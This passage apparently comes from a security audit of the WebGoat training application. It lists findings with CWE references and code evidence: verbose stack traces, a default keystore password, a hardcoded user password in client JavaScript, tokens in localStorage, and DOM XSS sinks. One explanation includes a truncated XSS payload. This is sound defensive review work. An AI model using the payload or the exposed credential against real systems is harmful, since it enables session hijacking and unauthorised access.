- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Stack traces are always included in error responses, leaking internal class names, file paths, library versions, and sometimes parameter values, aiding attackers in crafting targeted exploits.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the environment variable is not set, the TLS keystore is protected by the trivially guessable default password `password`, allowing anyone who obtains the keystore (shipped on the classpath) to extract the private key and impersonate the server.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side source
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user 'Jerry' is hardcoded in JavaScript shipped to the browser. Anyone can read it via view-source/devtools and authenticate as Jerry, bypassing authentication entirely.

### [LOW] Tokens stored in localStorage (XSS-stealable)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens in localStorage are readable by any injected script; an XSS flaw lets an attacker exfiltrate both tokens and hijack the session, including refreshing tokens after access-token expiry. HttpOnly cookies would mitigate this.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via unescaped rendering of server output in feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The AJAX response's `feedback` and `output` fields (which in WebGoat lessons echo user-supplied input, e.g. reflected command output or injected strings) are inserted into the DOM with `.html()` without sanitization. Additionally, `removeSlashesFromJSON` strips all backslashes (`\\(.)/g -> $1`), so any server-side escaping of quotes/HTML entities using backslash escapes is undone before rendering, actively defeating mitigation. An attacker who can inject markup into lesson input (e.g., `<img src=x onerror=...>`) achieves stored/reflected JavaScript execution in the victim's session (cookie theft, lesson-solving bypass, CSRF against the WebGoat session).

### [MEDIUM] DOM XSS via `showTestParam` writing untrusted parameter into HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:215-217`
- **CWE**: CWE-79
- **Evidence**:
```js
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: `param` is concatenated into a string passed to `.html()`. If any caller passes URL/route-derived or user-controlled data, arbitrary script executes in the page context. Use `.text()` instead.

### [LOW] Arbitrary callback/header function names taken from attacker-influenceable DOM attributes
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86-95`
- **CWE**: CWE-79
- **Evidence**:
```js
var prepareDataFunctionName = $(curForm).attr('prepareData');
...
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
```
- **Explanation**: Function names are read from form attributes and resolved against the global `webgoat.customjs` object. Combined with the DOM XSS above (which allows injecting a form with arbitrary attributes), an attacker can invoke any function in `webgoat.customjs` or supply arbitrary extra request headers, enabling forged submissions to other lesson endpoints from the victim's browser.
